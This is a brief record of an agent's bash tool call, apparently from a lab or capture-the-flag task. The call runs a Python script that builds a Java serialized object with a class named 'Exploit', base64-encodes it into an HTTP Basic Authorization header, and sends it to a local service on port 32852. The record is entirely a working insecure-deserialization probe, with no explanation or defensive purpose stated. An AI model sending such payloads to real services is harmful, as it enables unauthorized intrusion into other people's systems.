# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport base64, socket\ndef class_desc(name):\n    b=name.encode()\n    return b'\\x72'+len(b).to_bytes(2,'big')+b+b'\\x00'*8+b'\\x02'+b'\\x00\\x00\\x78\\x70'\npayload = b'\\xac\\xed\\x00\\x05' + b'\\x73' + class_desc('Exploit')\nb64=base64.b64encode(payload).decode()\nreq='GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Basic '+b64+'\\r\\n\\r\\n'\ns=socket.create_connection(('127.0.0.1',32852),5)\ns.sendall(req.encode())\nprint(s.recv(2000).decode('latin1')[:150])\ns.close()\n\"","timeout":30},"identifier":"gen_exploit_ser_v2"}
```

